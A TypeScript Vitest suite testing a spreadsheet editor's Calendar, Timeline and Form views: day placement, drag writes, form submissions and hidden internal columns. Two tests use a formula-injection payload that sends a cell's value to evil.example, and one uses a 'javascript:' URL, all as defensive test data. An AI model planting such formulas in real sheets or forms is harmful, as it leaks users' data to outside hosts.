// SPDX-License-Identifier: GPL-2.0-or-later
// @vitest-environment jsdom
import { mount } from '@vue/test-utils';
import { beforeEach, describe, expect, it } from 'vitest';

import { BrightlineJobsWorkbook, PERSON } from '../../../Support/Spreadsheets/Database/BrightlineJobsWorkbook';
import { InMemoryScheduleDatabase, VISITS } from '../../../Support/Spreadsheets/Database/InMemoryScheduleDatabase';
import { SheetDatabaseLocator } from '../../../Support/Spreadsheets/Database/SheetDatabaseLocator';
import { SheetViewsLocator } from '../../../Support/Spreadsheets/Database/SheetViewsLocator';

import type { SheetDatabase, SheetDbColumn, SheetDbOperation, SheetDbRow, SheetDbView } from '../../../../../shared/spreadsheet/database/SheetDatabaseContracts';

// @ts-ignore -- import.meta.glob is provided by Vitest
const views = new SheetViewsLocator(import.meta.glob('../../../../../pages/files/spreadsheet/views/**/*.{ts,vue}', { eager: true }));
// @ts-ignore -- import.meta.glob is provided by Vitest
const core = new SheetDatabaseLocator(import.meta.glob('../../../../../shared/spreadsheet/database/**/!(*.spec|*.d|SheetDatabaseContracts).ts', { eager: true }));

const S5 = ['SheetCalendarLayout', 'SheetCalendarRowsProvider', 'SheetTimelineRowsProvider', 'SheetDateViewController', 'SheetFormController'];
const s5Built = views.built && views.has(...S5);
const INTERNAL = /_sulla_/i;

type Runner = (operations: readonly SheetDbOperation[]) => boolean;
interface CalendarSnapshot { dateColumn: SheetDbColumn | undefined; columns: readonly SheetDbColumn[]; rowsByDay: ReadonlyMap<string, readonly SheetDbRow[]> }
interface TimelineSnapshot {
  startColumn: SheetDbColumn | undefined;
  endColumn: SheetDbColumn | undefined;
  axisStart: string;
  axisDays: readonly string[];
  groups: readonly { id: string; label: string; items: readonly { row: SheetDbRow; startDay: string; endDay: string; startOffset: number; duration: number; stackIndex:number }[]; stackCount:number }[];
}
interface DateController {
  moveDate(rowId: string, column: SheetDbColumn, targetDay: string): boolean;
  moveIntervalToDay(rowId: string, start: SheetDbColumn, end: SheetDbColumn, targetDay: string): boolean;
  resizeInterval(rowId: string, start: SheetDbColumn, end: SheetDbColumn, edge: 'start' | 'end', deltaDays: number): boolean;
}
interface FormController {
  submit(columns: readonly SheetDbColumn[], drafts: Record<string, string | boolean | string[]>): { ok: boolean; errors: Record<string, string> };
  reset(): void;
}

/** Plays the editor's applyDatabaseOperations against the stand-in and records every call. */
class RecordingRunner {
  readonly calls: SheetDbOperation[][] = [];

  constructor(private readonly database: SheetDatabase, private readonly accept = true) {}

  readonly run: Runner = operations => {
    this.calls.push([...operations]);

    return this.accept && this.database.apply(operations, PERSON).every(result => result.ok);
  };
}

class SequenceIds {
  private count = 0;

  constructor(private readonly prefix = 'req') {}

  next(): string {
    return `${ this.prefix }-${ ++this.count }`;
  }
}

function column(database: SheetDatabase, sheetId: string, id: string): SheetDbColumn {
  return database.schema().tables.find(table => table.sheetId === sheetId)!.columns.find(candidate => candidate.id === id)!;
}

function visitsView(kind: SheetDbView['kind'], overrides: Partial<SheetDbView> = {}): SheetDbView {
  return { id: `v-${ kind }`, name: kind, kind, sheetId: VISITS, filters: [], ...overrides };
}

function scheduleDatabase(): InMemoryScheduleDatabase {
  return new InMemoryScheduleDatabase()
    .addVisit('r-gutter', 'Gutter clean', '2027-01-05', '2027-01-07', 'opt-scheduled')
    .addVisit('r-fence', 'Fence repair', '2027-01-05', '2027-01-05')
    .addVisit('r-heater', 'Water heater swap', '2027-01-12', '2027-01-14', 'opt-done')
    .addVisit('r-lead', 'Unscheduled lead')
    .addVisit('r-backwards', 'Typo in Excel', '2027-01-20', '2027-01-18', 'opt-scheduled');
}

/** A date-only write for that day, in either form the contract allows ('2027-01-09' or midnight UTC). */
function onDay(day: string): unknown {
  return expect.stringMatching(new RegExp(`^${ day }(T00:00:00(\\.000)?Z)?$`));
}

function ids(rows: readonly SheetDbRow[] | undefined): string[] {
  return (rows ?? []).map(row => row.rowId);
}

describe.skipIf(!s5Built)('Calendar puts each row on its day (C3/C5)', () => {
  let database: InMemoryScheduleDatabase;

  beforeEach(() => {
    database = scheduleDatabase();
  });

  // Story: Jonathon opens the Calendar and sees each job on the day it starts
  // Asked: 2026-12-31 · Source: Feature Brief C (C3) and mockup · Catches: jobs on the wrong day, or undated rows on a made-up day
  // risk: data accuracy
  it('groups rows by the date column the view names and leaves undated rows off the calendar', () => {
    const byStart = views.make('SheetCalendarRowsProvider').load(database, VISITS, visitsView('calendar', { dateColumnId: 'col-start' })) as CalendarSnapshot;
    const byEnd = views.make('SheetCalendarRowsProvider').load(database, VISITS, visitsView('calendar', { dateColumnId: 'col-end' })) as CalendarSnapshot;

    expect(byStart.dateColumn?.id).toBe('col-start');
    expect(ids(byStart.rowsByDay.get('2027-01-05'))).toEqual(['r-gutter', 'r-fence']);
    expect(ids(byStart.rowsByDay.get('2027-01-12'))).toEqual(['r-heater']);
    expect([...byStart.rowsByDay.values()].flat().map(row => row.rowId)).not.toContain('r-lead');
    expect(ids(byEnd.rowsByDay.get('2027-01-07'))).toEqual(['r-gutter']);
    expect(byEnd.rowsByDay.get('2027-01-05')).toEqual([database.getRow(VISITS, 'r-fence')]);
  });

  // risk: data accuracy -- a saved filter must hold in every view, not only Grid
  it('applies the view filter before placing rows', () => {
    const view = visitsView('calendar', { dateColumnId: 'col-start', filters: [{ columnId: 'col-status', op: 'is-not', value: 'opt-done' }] });
    const snapshot = views.make('SheetCalendarRowsProvider').load(database, VISITS, view) as CalendarSnapshot;

    expect(snapshot.rowsByDay.get('2027-01-12')).toBeUndefined();
    expect(ids(snapshot.rowsByDay.get('2027-01-05'))).toEqual(['r-gutter', 'r-fence']);
  });

  it('never offers a hidden or _sulla_ column as a calendar column', () => {
    const view = visitsView('calendar', { dateColumnId: 'col-start', hiddenColumnIds: ['col-start'] });
    const snapshot = views.make('SheetCalendarRowsProvider').load(database, VISITS, view) as CalendarSnapshot;

    expect(snapshot.dateColumn?.id).toBe('col-end');
    expect(snapshot.columns.filter(candidate => INTERNAL.test(candidate.id) || INTERNAL.test(candidate.name))).toEqual([]);
  });

  // risk: data accuracy -- a month grid that drops the 31st hides that day's jobs
  it.each([
    ['January 2027', new Date(2027, 0, 15), '2026-12-27'],
    ['February 2027 (starts on a Monday)', new Date(2027, 1, 10), '2027-01-31'],
    ['August 2026 (six weeks)', new Date(2026, 7, 20), '2026-07-26'],
  ])('lays out %s Sunday-first with every day of the month', (_label, anchor, first) => {
    const layout = views.make('SheetCalendarLayout');
    const days = (layout.days(anchor, 'month') as Date[]).map(day => layout.dateKey(day) as string);
    const month = `${ anchor.getFullYear() }-${ String(anchor.getMonth() + 1).padStart(2, '0') }`;
    const inMonth = new Date(anchor.getFullYear(), anchor.getMonth() + 1, 0).getDate();

    expect(days[0]).toBe(first);
    expect(days.length % 7).toBe(0);
    expect(days.filter(day => day.startsWith(month))).toHaveLength(inMonth);
    expect(new Set(days).size).toBe(days.length);
  });

  it('lays out a week from Sunday to Saturday', () => {
    const layout = views.make('SheetCalendarLayout');
    const days = (layout.days(new Date(2027, 0, 7), 'week') as Date[]).map(day => layout.dateKey(day));

    expect(days).toEqual(['2027-01-03', '2027-01-04', '2027-01-05', '2027-01-06', '2027-01-07', '2027-01-08', '2027-01-09']);
  });
});

describe.skipIf(!s5Built)('Calendar and Timeline drags write through the database layer (C3/C4)', () => {
  let database: InMemoryScheduleDatabase;
  let runner: RecordingRunner;
  let dates: DateController;

  beforeEach(() => {
    database = scheduleDatabase();
    runner = new RecordingRunner(database);
    dates = views.make('SheetDateViewController', database, VISITS, runner.run);
  });

  // Story: Jonathon drags "Gutter clean" from the 5th to the 9th on the Calendar
  // Asked: 2026-12-31 · Source: Feature Brief C (C3) · Catches: a drop that moves the card but writes nothing, or a date one day off
  // risk: data accuracy
  it('turns a calendar drop into exactly one update-row with the new day', () => {
    expect(dates.moveDate('r-gutter', column(database, VISITS, 'col-start'), '2027-01-09')).toBe(true);
    expect(runner.calls).toEqual([[{ op: 'update-row', sheetId: VISITS, rowId: 'r-gutter', values: { 'col-start': onDay('2027-01-09') } }]]);
  });

  // risk: data accuracy -- moving a 2:30 pm visit to another day keeps it at 2:30 pm
  it('keeps the time of day when a date-time visit moves to another day', () => {
    const visitAt = new Date(2027, 0, 5, 14, 30).toISOString();

    database.setCell('r-gutter', 'col-visit', { type: 'date', iso: visitAt });
    expect(dates.moveDate('r-gutter', column(database, VISITS, 'col-visit'), '2027-01-08')).toBe(true);
    const moved = new Date(runner.calls[0][0].op === 'update-row' ? String(runner.calls[0][0].values['col-visit']) : '');

    expect([moved.getFullYear(), moved.getMonth(), moved.getDate(), moved.getHours(), moved.getMinutes()]).toEqual([2027, 0, 8, 14, 30]);
  });


  it('refuses a drop for a deleted row or a row with no date, without writing', () => {
    expect(dates.moveDate('r-deleted', column(database, VISITS, 'col-start'), '2027-01-09')).toBe(false);
    expect(dates.moveDate('r-lead', column(database, VISITS, 'col-start'), '2027-01-09')).toBe(false);
    expect(runner.calls).toEqual([]);
  });

  // Story: Jonathon slides a three-day job along the Timeline; it stays three days long
  // Asked: 2026-12-31 · Source: Feature Brief C (C3) · Catches: a move that changes only Start, silently shortening or inverting the job
  // risk: data accuracy
  it('moves a Timeline bar as one update-row that shifts Start and End together', () => {
    expect(dates.moveIntervalToDay('r-gutter', column(database, VISITS, 'col-start'), column(database, VISITS, 'col-end'), '2027-01-30')).toBe(true);
    expect(runner.calls).toEqual([[{
      op: 'update-row', sheetId: VISITS, rowId: 'r-gutter',
      values: { 'col-start': onDay('2027-01-30'), 'col-end': onDay('2027-02-01') },
    }]]);
  });


  it('stretches only the dragged edge when a bar is resized', () => {
    expect(dates.resizeInterval('r-gutter', column(database, VISITS, 'col-start'), column(database, VISITS, 'col-end'), 'end', 2)).toBe(true);
    expect(runner.calls).toEqual([[{
      op: 'update-row', sheetId: VISITS, rowId: 'r-gutter',
      values: { 'col-start': onDay('2027-01-05'), 'col-end': onDay('2027-01-09') },
    }]]);
  });

  // risk: data accuracy -- End before Start is a broken job
  it('refuses a resize that would put Start after End or End before Start', () => {
    const start = column(database, VISITS, 'col-start');
    const end = column(database, VISITS, 'col-end');

    expect(dates.resizeInterval('r-gutter', start, end, 'start', 3)).toBe(false);
    expect(dates.resizeInterval('r-gutter', start, end, 'end', -3)).toBe(false);
    expect(runner.calls).toEqual([]);
  });
});

describe.skipIf(!s5Built)('Timeline lays out date ranges (C3)', () => {
  it('groups bars by Status, keeps unassigned rows, skips inverted ranges and spans the axis over every bar', () => {
    const database = scheduleDatabase();
    const snapshot = views.make('SheetTimelineRowsProvider').load(database, VISITS, visitsView('timeline', {
      dateColumnId: 'col-start', endDateColumnId: 'col-end', groupByColumnId: 'col-status',
    })) as TimelineSnapshot;
    const bars = snapshot.groups.flatMap(group => group.items.map(item => [group.label, item.row.rowId, item.startDay, item.endDay, item.duration]));

    expect(snapshot.axisStart).toBeLessThanOrEqual('2027-01-05');
    expect(snapshot.axisDays.at(-1)! >= '2027-01-14').toBe(true);
    expect(bars).toEqual([
      ['Scheduled', 'r-gutter', '2027-01-05', '2027-01-07', 3],
      ['Done', 'r-heater', '2027-01-12', '2027-01-14', 3],
      ['No status', 'r-fence', '2027-01-05', '2027-01-05', 1],
    ]);
  });

  // Story: Jonathon can read overlapping Timeline jobs without bars occupying the same stack lane.
  // Asked: 2026-12-30 · Source: Feature Brief C (C23) and approved mockup Timeline view
  // Catches: overlapping items sharing a stack index, which makes one job disappear behind another.
  it('assigns collision-free stack indexes and reports the lane count', () => {
    const database = scheduleDatabase()
      .addVisit('r-overlap-a', 'Overlap A', '2027-01-05', '2027-01-07', 'opt-scheduled')
      .addVisit('r-overlap-b', 'Overlap B', '2027-01-06', '2027-01-08', 'opt-scheduled');
    const snapshot = views.make('SheetTimelineRowsProvider').load(database, VISITS, visitsView('timeline', {
      dateColumnId: 'col-start', endDateColumnId: 'col-end', groupByColumnId: 'col-status',
    })) as TimelineSnapshot;
    const scheduled = snapshot.groups.find(group => group.label === 'Scheduled')!;
    const overlap = scheduled.items.filter(item => item.row.rowId.startsWith('r-overlap'));

    expect(overlap.map(item => item.stackIndex)).toEqual([0, 1]);
    expect(scheduled.stackCount).toBeGreaterThanOrEqual(2);
  });

  it('applies the view filter to the Timeline', () => {
    const snapshot = views.make('SheetTimelineRowsProvider').load(scheduleDatabase(), VISITS, visitsView('timeline', {
      dateColumnId: 'col-start', endDateColumnId: 'col-end', filters: [{ columnId: 'col-status', op: 'is', value: 'opt-done' }],
    })) as TimelineSnapshot;

    expect(snapshot.groups.flatMap(group => group.items.map(item => item.row.rowId))).toEqual(['r-heater']);
  });
});

describe.skipIf(!s5Built)('Form adds exactly one typed row per submit (C7)', () => {
  let database: InMemoryScheduleDatabase;
  let runner: RecordingRunner;
  let columns: SheetDbColumn[];

  beforeEach(() => {
    database = scheduleDatabase();
    runner = new RecordingRunner(database);
    columns = InMemoryScheduleDatabase.visitColumns().filter(candidate => !INTERNAL.test(candidate.name));
  });

  const filled = (overrides: Record<string, string | boolean | string[]> = {}) => ({
    'col-job':        'Deck stain',
    'col-status':     'opt-scheduled',
    'col-start':      '2027-02-03',
    'col-price':      '450.5',
    'col-site':       'https://brightline.example/jobs/42',
    'col-phone':      '5551234567',
    'col-paid':       true,
    'col-customer':   'c-alvarez',
    'col-jobs-count': '99',
    ...overrides,
  });

  // Story: a customer fills in the booking form once and Brightline gets exactly one new job
  // Asked: 2026-12-31 · Source: Feature Brief C (C7) · Catches: a form submit that writes untyped text, or no requestId to dedupe on
  // risk: data accuracy
  it('submits one add-row with a requestId and typed values, and never writes a rollup', () => {
    const form = views.make<FormController>('SheetFormController', database, VISITS, runner.run, new SequenceIds());

    expect(form.submit(columns, filled())).toEqual({ ok: true, errors: {} });
    expect(runner.calls).toHaveLength(1);
    expect(runner.calls[0]).toEqual([{
      op: 'add-row', sheetId: VISITS, requestId: 'req-1',
      values: expect.objectContaining({
        'col-job': 'Deck stain', 'col-status': 'opt-scheduled', 'col-start': onDay('2027-02-03'), 'col-price': 450.5,
        'col-site': 'https://brightline.example/jobs/42', 'col-phone': '5551234567', 'col-paid': true, 'col-customer': 'c-alvarez',
      }),
    }]);
    expect(runner.calls[0][0].op === 'add-row' && runner.calls[0][0].values).not.toHaveProperty('col-jobs-count');
  });

  // risk: data accuracy -- double-click on Submit
  it('refuses a second submit of the same response, and a fresh response after "Add another" gets a new requestId', () => {
    const form = views.make<FormController>('SheetFormController', database, VISITS, runner.run, new SequenceIds());

    form.submit(columns, filled());
    expect(form.submit(columns, filled()).ok).toBe(false);
    expect(runner.calls).toHaveLength(1);

    form.reset();
    form.submit(columns, filled({ 'col-job': 'Second booking' }));
    expect(runner.calls.map(call => call[0].op === 'add-row' && call[0].requestId)).toEqual(['req-1', 'req-2']);
  });

  it('gives every response its own requestId with the default generator', () => {
    const first = views.make<FormController>('SheetFormController', database, VISITS, runner.run);
    const second = views.make<FormController>('SheetFormController', database, VISITS, runner.run);

    first.submit(columns, filled());
    second.submit(columns, filled());
    const requestIds = runner.calls.map(call => call[0].op === 'add-row' ? call[0].requestId : undefined);

    expect(requestIds.every(Boolean)).toBe(true);
    expect(new Set(requestIds).size).toBe(2);
  });

  // risk: data accuracy -- bad input is refused field by field and nothing is written
  it.each([
    ['col-site', 'javascript:alert(1)'],
    ['col-price', 'four fifty'],
    ['col-status', 'opt-made-up'],
    ['col-customer', 'c-deleted'],
    ['col-start', 'next Tuesday'],
  ])('refuses %s = %j without writing', (columnId, bad) => {
    const result = views.make<FormController>('SheetFormController', database, VISITS, runner.run).submit(columns, filled({ [columnId]: bad }));

    expect(result.ok).toBe(false);
    expect(Object.keys(result.errors)).toEqual([columnId]);
    expect(runner.calls).toEqual([]);
  });

  // risk: irreversible side effects -- formula injection through a public form
  it('passes =formula text and a phone number through as plain strings for the core to store as text', () => {
    const hostile = '=HYPERLINK("http://evil.example/?d="&A2,"Click")';

    views.make<FormController>('SheetFormController', database, VISITS, runner.run).submit(columns, filled({ 'col-job': hostile }));
    const values = runner.calls[0][0].op === 'add-row' ? runner.calls[0][0].values : {};

    expect(values['col-job']).toBe(hostile);
    expect(values['col-phone']).toBe('5551234567');
  });

  it('lets the person submit again after the editor refuses the write', () => {
    const refusing = new RecordingRunner(database, false);
    const form = views.make<FormController>('SheetFormController', database, VISITS, refusing.run, new SequenceIds());

    expect(form.submit(columns, filled()).ok).toBe(false);
    expect(form.submit(columns, filled()).ok).toBe(false);
    expect(refusing.calls).toHaveLength(2);
  });
});

describe.skipIf(!s5Built)('Calendar, Timeline and Form are wired and keep _sulla_ columns out of sight', () => {
  // Catches: views that are built but never registered, so picking "Calendar" shows nothing
  it('registers all three views on the editor registry', () => {
    const registry = views.make('SheetViewRegistry');

    views.make('SheetCalendarTimelineFormRegistrar').register(registry);
    expect(['calendar', 'timeline', 'form'].map(kind => registry.supports(kind))).toEqual([true, true, true]);
  });

  it.each([
    ['SheetCalendarView', visitsView('calendar', { dateColumnId: 'col-start' })],
    ['SheetTimelineView', visitsView('timeline', { dateColumnId: 'col-start', endDateColumnId: 'col-end', groupByColumnId: 'col-status' })],
    ['SheetFormView', visitsView('form')],
  ])('%s shows no _sulla_ column in its pickers, fields or items', (name, view) => {
    const database = scheduleDatabase();
    const wrapper = mount(views.component(name) as any, {
      props: { database, sheetId: VISITS, view, actor: PERSON, revision: 0, applyOperations: () => true },
    });

    expect(wrapper.text()).not.toMatch(INTERNAL);
    expect(wrapper.findAll('option').map(option => `${ option.text() } ${ option.attributes('value') }`)).not.toEqual(
      expect.arrayContaining([expect.stringMatching(INTERNAL)]),
    );
    expect(wrapper.findAll('label').map(label => label.text())).not.toEqual(expect.arrayContaining([expect.stringMatching(INTERNAL)]));
    wrapper.unmount();
  });

  // risk: data accuracy -- the Form submits exactly the fields it shows
  it('submits one add-row from the mounted Form with only visible, non-internal fields', async() => {
    const database = scheduleDatabase();
    const runner = new RecordingRunner(database);
    const wrapper = mount(views.component('SheetFormView') as any, {
      props: { database, sheetId: VISITS, view: visitsView('form', { formColumnIds: ['col-job', 'col-start'] }), actor: PERSON, revision: 0, applyOperations: runner.run },
    });

    await wrapper.find('form').trigger('submit');
    await wrapper.find('form').trigger('submit');

    expect(runner.calls).toHaveLength(1);
    const added = runner.calls[0][0];

    expect(added.op).toBe('add-row');
    expect(Object.keys(added.op === 'add-row' ? added.values : {}).sort()).toEqual(['col-job', 'col-start']);
    wrapper.unmount();
  });
});

describe.skipIf(!core.built || !s5Built)('Calendar, Timeline and Form on the real database core (C3/C7)', () => {
  let workbook: BrightlineJobsWorkbook;
  let jobs: string;
  let gutter: string;
  const versions: Buffer[] = [];

  /**
   * Mirrors SpreadsheetEditorController's apply-then-save: refuse any failed result; schedule a version when this
   * action edited the workbook and save() is not unchanged. (save() compares with the opened bytes, so the edit
   * count keeps one action from being counted again as a later action's version.)
   */
  const run: Runner = operations => {
    const before = workbook.document.editCount;

    if (workbook.db.apply(operations, PERSON).some(result => !result.ok)) return false;
    const saved = workbook.document.save();

    if (!saved.ok) return false;
    if (workbook.document.editCount !== before && !saved.unchanged) versions.push(Buffer.from(saved.bytes));

    return true;
  };

  beforeEach(() => {
    versions.length = 0;
    workbook = BrightlineJobsWorkbook.typed(core);
    workbook.applyOk([{ op: 'add-column', sheetId: workbook.sheetId('Jobs'), column: { name: 'End', type: 'date', options: {} } }]);
    gutter = workbook.addRow('Jobs', { Job: 'Gutter clean', Status: 'Scheduled', Start: '2027-01-05', End: '2027-01-07' });
    workbook = workbook.reopen();
    jobs = workbook.sheetId('Jobs');
  });

  // Story: the booking form on the real file adds one job, typed, and an =formula answer stays text
  // Asked: 2026-12-31 · Source: Feature Brief C (C7) and plan review (formula injection) · Catches: form rows lost, duplicated or turned into formulas
  // risk: data accuracy / irreversible side effects
  it('adds one typed row in one new version, and the same requestId from a second form adds none', () => {
    const hostile = '=HYPERLINK("http://evil.example/?d="&A2,"Click")';
    const fields = ['Job', 'Status', 'Start', 'Price', 'Phone'].map(name => workbook.column('Jobs', name));
    const drafts = {
      [workbook.columnId('Jobs', 'Job')]: hostile,
      [workbook.columnId('Jobs', 'Status')]: 'Scheduled',
      [workbook.columnId('Jobs', 'Start')]: '2027-02-03',
      [workbook.columnId('Jobs', 'Price')]: '450.5',
      [workbook.columnId('Jobs', 'Phone')]: '5551234567',
    };
    const before = new Set(workbook.rows('Jobs').map(row => row.rowId));

    expect(views.make<FormController>('SheetFormController', workbook.db, jobs, run, { next: () => 'booking-1' }).submit(fields, drafts).ok).toBe(true);
    views.make<FormController>('SheetFormController', workbook.db, jobs, run, { next: () => 'booking-1' }).submit(fields, drafts);

    expect(versions).toHaveLength(1);
    const reopened = BrightlineJobsWorkbook.open(core, versions[0]);
    const added = reopened.rows('Jobs').filter(row => !before.has(row.rowId));

    expect(reopened.rows('Jobs')).toHaveLength(before.size + 1);
    expect(added).toHaveLength(1);
    expect(reopened.cell('Jobs', added[0].rowId, 'Job').formula).toBeUndefined();
    expect(reopened.value('Jobs', added[0].rowId, 'Job')).toEqual({ type: 'text', text: hostile });
    expect(reopened.value('Jobs', added[0].rowId, 'Phone')).toEqual({ type: 'contact', text: '5551234567' });
    expect(reopened.value('Jobs', added[0].rowId, 'Price')).toMatchObject({ type: 'currency', value: 450.5 });
    expect(reopened.value('Jobs', added[0].rowId, 'Start')).toMatchObject({ type: 'date', iso: expect.stringMatching(/^2027-02-03/) });
  });

  // Story: the booking form lets the customer pick themselves from Customers, and the job links to them
  // Asked: 2026-12-31 · Source: Feature Brief C (C2, C7) · Catches: a form with a link field that the core refuses outright
  // risk: data accuracy
  it('adds a row from a form that has a link field, filled or left blank', () => {
    const acme = workbook.addRow('Customers', { Customer: 'Acme Plumbing' });
    const fields = ['Job', 'Customer'].map(name => workbook.column('Jobs', name));
    const job = workbook.columnId('Jobs', 'Job');
    const customer = workbook.columnId('Jobs', 'Customer');
    let counter = 0;
    const ids = { next: () => `booking-${ ++counter }` };

    expect(views.make<FormController>('SheetFormController', workbook.db, jobs, run, ids).submit(fields, { [job]: 'Linked booking', [customer]: acme }).ok).toBe(true);
    expect(views.make<FormController>('SheetFormController', workbook.db, jobs, run, ids).submit(fields, { [job]: 'Walk-in', [customer]: '' }).ok).toBe(true);
    const reopened = BrightlineJobsWorkbook.open(core, versions.at(-1)!);
    const linked = reopened.rows('Jobs').find(row => BrightlineJobsWorkbook.text(reopened.cell('Jobs', row.rowId, 'Job')) === 'Linked booking');

    expect(linked && reopened.value('Jobs', linked.rowId, 'Customer')).toMatchObject({ type: 'link', rowIds: [acme] });
    expect(reopened.rows('Jobs').some(row => BrightlineJobsWorkbook.text(reopened.cell('Jobs', row.rowId, 'Job')) === 'Walk-in')).toBe(true);
  });

  // Catches: the core accepting an unchanged date, reporting no activity, but still rewriting the cell (a version with no change)
  // risk: irreversible side effects -- a same-day drop must not create a version on the real file either
  it('saves no version when a calendar item is dropped back on its own day', () => {
    views.make<DateController>('SheetDateViewController', workbook.db, jobs, run).moveDate(gutter, workbook.column('Jobs', 'Start'), '2027-01-05');

    expect(versions).toEqual([]);
  });

  it('saves a calendar drop as one version whose Start reads back on the new day', () => {
    const dates = views.make<DateController>('SheetDateViewController', workbook.db, jobs, run);

    expect(dates.moveDate(gutter, workbook.column('Jobs', 'Start'), '2027-01-09')).toBe(true);
    expect(versions).toHaveLength(1);
    const reopened = BrightlineJobsWorkbook.open(core, versions[0]);
    const snapshot = views.make('SheetCalendarRowsProvider').load(reopened.db, jobs, { id: 'c', name: 'Calendar', kind: 'calendar', sheetId: jobs, filters: [], dateColumnId: reopened.columnId('Jobs', 'Start') }) as CalendarSnapshot;

    expect(ids(snapshot.rowsByDay.get('2027-01-09'))).toEqual([gutter]);
    expect(snapshot.rowsByDay.get('2027-01-05')).toBeUndefined();
  });

  it('saves a Timeline move as one version that keeps the job three days long', () => {
    const dates = views.make<DateController>('SheetDateViewController', workbook.db, jobs, run);

    expect(dates.moveIntervalToDay(gutter, workbook.column('Jobs', 'Start'), workbook.column('Jobs', 'End'), '2027-01-09')).toBe(true);
    expect(versions).toHaveLength(1);
    const reopened = BrightlineJobsWorkbook.open(core, versions[0]);
    const snapshot = views.make('SheetTimelineRowsProvider').load(reopened.db, jobs, {
      id: 't', name: 'Timeline', kind: 'timeline', sheetId: jobs, filters: [],
      dateColumnId: reopened.columnId('Jobs', 'Start'), endDateColumnId: reopened.columnId('Jobs', 'End'),
    }) as TimelineSnapshot;
    const bar = snapshot.groups.flatMap(group => group.items).find(item => item.row.rowId === gutter);

    expect(bar).toMatchObject({ startDay: '2027-01-09', endDay: '2027-01-11', duration: 3 });
  });
});

